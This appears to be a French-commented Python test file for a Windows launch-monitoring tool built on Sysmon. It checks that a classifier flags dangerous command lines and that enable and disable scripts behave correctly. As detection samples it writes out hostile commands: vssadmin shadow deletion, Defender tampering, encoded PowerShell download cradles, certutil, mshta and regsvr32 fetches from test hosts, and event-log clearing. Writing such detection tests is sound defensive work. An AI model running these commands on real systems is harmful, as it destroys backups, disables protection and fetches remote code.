"""Lancements : règles de détection, suivi du journal de Sysmon et commandes d'activation."""
import base64
import shutil
import subprocess
import sys
import tempfile
import unittest
import winreg
import xml.etree.ElementTree as ET
from pathlib import Path
from unittest import mock

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))
from core import launches  # noqa: E402
from core.defender import Event  # noqa: E402
from core.launches import LAUNCH, OFF, ON, SHIELD  # noqa: E402
from core.threats import RISK_CRITICAL, RISK_DANGER, RISK_NONE  # noqa: E402

S32 = r"C:\Windows\System32"
PS = S32 + r"\WindowsPowerShell\v1.0\powershell.exe"
EXPLORER = r"C:\Windows\explorer.exe"
SID = "S-1-5-21-1-2-3-1001"


def data(image, command="", parent=EXPLORER, **more):
    return {"Image": image, "CommandLine": command, "ParentImage": parent, "ProcessId": "999999", "User": "PC\\moi", **more}


def encoded(text):
    return "powershell -nop -enc " + base64.b64encode(text.encode("utf-16-le")).decode()


class JudgeTest(unittest.TestCase):
    def check(self, expected, *args, **more):
        self.assertEqual(launches.judge(data(*args, **more))[0], expected, args)

    def test_attacks(self):
        word = r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE"
        self.check(RISK_CRITICAL, S32 + r"\cmd.exe", "cmd /c x", word)
        self.check(RISK_CRITICAL, S32 + r"\vssadmin.exe", "vssadmin.exe Delete Shadows /all /quiet")
        self.check(RISK_CRITICAL, S32 + r"\bcdedit.exe", "bcdedit /set {default} recoveryenabled no")
        self.check(RISK_CRITICAL, PS, "powershell Add-MpPreference -ExclusionPath 'C:\\'")
        self.check(RISK_CRITICAL, PS, encoded("Set-MpPreference -DisableRealtimeMonitoring $true"))
        self.check(RISK_DANGER, PS, "powershell -w hidden -c \"iex (iwr http://x.test/a)\"")
        self.check(RISK_DANGER, PS, encoded("IEX (New-Object Net.WebClient).DownloadString('http://x.test')"))
        self.check(RISK_DANGER, S32 + r"\certutil.exe", "certutil -urlcache -f http://x.test/a a.exe")
        self.check(RISK_DANGER, S32 + r"\mshta.exe", "mshta http://x.test/a.hta")
        self.check(RISK_DANGER, S32 + r"\regsvr32.exe", "regsvr32 /s /n /u /i:http://x.test/a.sct scrobj.dll")
        self.check(RISK_DANGER, S32 + r"\wscript.exe", r'wscript "C:\Users\moi\Downloads\facture.js"')
        self.check(RISK_DANGER, S32 + r"\wevtutil.exe", "wevtutil cl Security")
        self.check(RISK_DANGER, r"D:\a\svc.exe", "svc", OriginalFileName="PowerShell.EXE")

    def test_ordinary_launches(self):
        self.check(RISK_NONE, S32 + r"\cmd.exe", "cmd /c dir")
        self.check(RISK_NONE, PS, "powershell Get-MpPreference")
        self.check(RISK_NONE, PS, encoded("Get-ChildItem"), OriginalFileName="PowerShell.EXE")
        self.check(RISK_NONE, PS, "powershell Remove-MpPreference -ExclusionPath 'C:\\'")  # réparation faite par Lympha
        self.check(RISK_NONE, PS, "powershell iwr https://x.test/setup.zip -OutFile setup.zip")
        self.check(RISK_NONE, S32 + r"\vssadmin.exe", "vssadmin list shadows")
        self.check(RISK_NONE, r"C:\Program Files\Git\usr\bin\grep.exe", "grep 'vssadmin delete shadows' notes.md")
        self.check(RISK_NONE, r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE", "winword a.docx")
        self.check(RISK_NONE, "", "")
        for script in (launches.enable_script(SID), launches.disable_script()):
            self.check(RISK_NONE, PS, script)

    def test_hidden_command_is_shown(self):
        self.assertIn("Get-ChildItem", launches.decoded(encoded("Get-ChildItem")))
        self.assertEqual(launches.decoded("powershell -enc %%%"), "powershell -enc %%%")


# Fausses commandes de Windows : le vrai texte est exécuté sans rien installer.
FAKES = r"""
$script:restart=$false;$script:code=0
function Enable-WindowsOptionalFeature{[pscustomobject]@{RestartNeeded=$script:restart}}
function Disable-WindowsOptionalFeature{}
function Get-Service{}
function Start-Process($f,$ArgumentList){
  $global:asked=$ArgumentList
  if($ArgumentList[1] -like '*.xml'){$global:xml=[IO.File]::ReadAllText($ArgumentList[1])}
  $p=[pscustomobject]@{Handle=1;ExitCode=$script:code}
  $p|Add-Member ScriptMethod WaitForExit {$true} -PassThru
}
function New-Object($n,$c){
  if($n -like '*EventLogConfiguration'){
    $global:log=[pscustomobject]@{SecurityDescriptor='O:BAG:SYD:(A;;0x7;;;BA)S:(AU;;;;;WD)';MaximumSizeInBytes=0;IsEnabled=$false}
    $global:log|Add-Member ScriptMethod SaveChanges {} -PassThru
  }
}
"""


class ScriptTest(unittest.TestCase):
    KEY = r"Software\LymphaTest\Sysmon"

    def setUp(self):
        self.folder = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, self.folder, True)
        self.addCleanup(self.remove)

    def remove(self):
        try:
            winreg.DeleteKey(winreg.HKEY_CURRENT_USER, self.KEY)
        except OSError:
            pass

    def run_script(self, script, before="", exe="cmd.exe"):
        script = script.replace("HKLM:\\" + launches._STATUS_KEY, "HKCU:\\" + self.KEY)
        script = script.replace("System32\\sysmon.exe", "System32\\" + exe)
        script = script.replace("Join-Path $env:SystemRoot ('Temp\\lympha-'", f"Join-Path '{self.folder}' ('lympha-'")
        path = self.folder / "essai.ps1"
        path.write_text(f"{FAKES}{before}\n& {{{script}}}\n$global:asked -join '|';$global:xml;"
                        "if($global:log){$global:log.SecurityDescriptor}", encoding="utf-8-sig")
        done = subprocess.run(["powershell.exe", "-NoProfile", "-NonInteractive", "-ExecutionPolicy", "Bypass", "-File",
                               str(path)], capture_output=True, text=True, creationflags=subprocess.CREATE_NO_WINDOW)
        try:
            with winreg.OpenKey(winreg.HKEY_CURRENT_USER, self.KEY) as key:
                note = winreg.QueryValueEx(key, "Sysmon")[0]
        except OSError:
            note = ""
        return note.partition("|")[2], done.stdout, done.stderr

    def test_config(self):
        root = ET.fromstring(launches.config_xml())
        kept = [e.tag for g in root.iter("RuleGroup") for e in g if len(e) or e.get("onmatch") == "exclude"]
        self.assertEqual(kept, ["ProcessCreate", "CreateRemoteThread", "ProcessAccess", "WmiEvent", "ProcessTampering"])

    def test_only_a_real_account_gets_access(self):
        for sid in ("", "S-1-5-21-1)(A;;0x7;;;WD", "Everyone", "S-1-1-0'"):
            with self.assertRaises(ValueError):
                launches.enable_script(sid)
        self.assertRegex(launches.user_sid(), r"^S-1-(5|12)-[\d-]+$")

    def test_enable(self):
        self.assertNotIn('"', launches.enable_script(SID))  # passe tel quel dans une ligne de commande
        note, out, err = self.run_script(launches.enable_script(SID))
        self.assertEqual(note, "ok", err)
        self.assertIn("-i|", out)
        self.assertIn(launches.config_xml(), out.replace("'", '"'))
        self.assertIn(f"D:(A;;0x1;;;{SID})(A;;0x7;;;BA)S:(AU", out)
        self.assertEqual(list(self.folder.glob("lympha-*")), [])  # réglage temporaire effacé

    def test_failure_restart_and_disable(self):
        script = launches.enable_script(SID)
        self.assertEqual(self.run_script(script, "$script:code=5")[0], "erreur : Sysmon a renvoye le code 5")
        self.assertEqual(self.run_script(script, "$script:restart=$true", "absent-lympha.exe")[0], "redemarrer")
        self.assertTrue(self.run_script(script, "", "absent-lympha.exe")[0].startswith("erreur"))
        self.assertEqual(self.run_script(launches.disable_script())[0], "off")

    def test_old_result_is_ignored(self):
        with mock.patch.object(launches, "_value", return_value="1000|ok"):
            self.assertEqual([launches.last_result(t) for t in (0, 900, 1001)], ["ok", "ok", ""])


class MonitorTest(unittest.TestCase):
    def setUp(self):
        self.folder = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, self.folder, True)
        self.events, self.now, self.state, self.risk, self.alive = [], 1000.0, ON, (RISK_NONE, []), None
        for name, value in (("query", self.query), ("state", lambda: self.state), ("file_risks", lambda _p: self.risk),
                            ("process_times", lambda _pid: self.alive)):
            patch = mock.patch.object(launches, name, value)
            patch.start()
            self.addCleanup(patch.stop)
        self.add(S32 + r"\vssadmin.exe", "vssadmin delete shadows")  # avant l'activation : jamais annoncé
        self.monitor = self.open()

    def open(self, **more):
        return launches.Monitor(self.folder / "lancements.json", lambda: self.now, **more)

    def query(self, _channel, where, limit):
        found = self.events
        if "EventRecordID > " in where:
            found = [e for e in found if e.record > int(where.rpartition("> ")[2])]
        elif "<= " in where:
            found = [e for e in found if e.id == 1 and e.record <= int(where.rpartition("<= ")[2])]
        return found[::-1][:limit]

    def add(self, image, command="", event_id=1, **more):
        record = (self.events[-1].record if self.events else 0) + 1
        self.events.append(Event(record, event_id, self.now, data(image, command, **more)))

    def test_new_launches_only(self):
        self.assertEqual(self.monitor.poll(), [])
        self.assertEqual(len(self.monitor.rows()), 1)
        self.add(PS, "powershell iex (irm http://x.test)")
        self.add(S32 + r"\notepad.exe", "notepad")
        found = self.monitor.poll()
        self.assertEqual([(n.kind, n.level) for n in found], [(LAUNCH, RISK_DANGER)])
        self.assertEqual([r.name for r in self.monitor.rows()], ["notepad.exe", "powershell.exe", "vssadmin.exe"])
        self.monitor = self.open()
        self.assertEqual(self.monitor.poll(), [])
        self.assertEqual(len(self.monitor.rows()), 3)
        self.add(PS, "powershell iex (irm http://x.test)")  # même commande : déjà annoncée
        self.add(PS, "powershell iex (irm http://autre.test)")
        self.assertEqual(len(self.monitor.poll()), 1)

    def test_short_lived_program(self):
        self.monitor.poll()
        self.risk = RISK_DANGER, ["Raison"]
        self.add(r"D:\a\bref.exe")
        self.assertFalse(self.monitor.poll()[0].quiet)
        self.alive = (1, 0.0)
        self.add(r"D:\a\actif.exe")
        self.assertTrue(self.monitor.poll()[0].quiet)
        self.monitor.trusted = lambda _p: True
        self.add(r"D:\a\confiance.exe")
        self.assertEqual(self.monitor.poll(), [])

    def test_other_events(self):
        self.monitor.poll()
        self.add("", event_id=10, SourceImage=r"D:\a\vol.exe")
        self.add("", event_id=10, SourceImage=r"C:\Program Files\Antivirus\av.exe")
        self.add(r"D:\a\appli.exe", event_id=25)
        self.add("", event_id=20, Operation="Created", Destination="powershell -enc x")
        self.add("", event_id=20, Operation="Created", Destination="SCM Event Log Consumer cmd")
        self.assertEqual([n.level for n in self.monitor.poll()], [RISK_CRITICAL, RISK_DANGER])

    def test_switched_off_or_cleared(self):
        self.monitor.poll()
        self.add(PS)
        self.monitor.poll()
        self.events = []
        self.assertIn("effacé", self.monitor.poll()[0].title)
        self.state = OFF
        self.assertEqual([n.kind for n in self.monitor.poll()], [SHIELD])
        self.assertEqual(self.monitor.poll(), [])

    def test_switched_off_by_the_user(self):
        self.monitor.poll()
        with mock.patch.object(launches, "_powershell", return_value=True):
            self.assertTrue(self.monitor.set_active(False))
        self.state = OFF
        self.assertEqual(self.monitor.poll(), [])

    def test_refused_request_changes_nothing(self):
        self.monitor.poll()
        with mock.patch.object(launches, "_powershell", return_value=False):
            self.assertFalse(self.monitor.set_active(False))
        self.state = OFF
        self.assertEqual(len(self.monitor.poll()), 1)  # l'arrêt ne vient donc pas de Lympha

    def test_never_enabled(self):
        self.state = OFF
        self.assertEqual((self.monitor.poll(), self.monitor.rows()), ([], []))


if __name__ == "__main__":
    unittest.main()
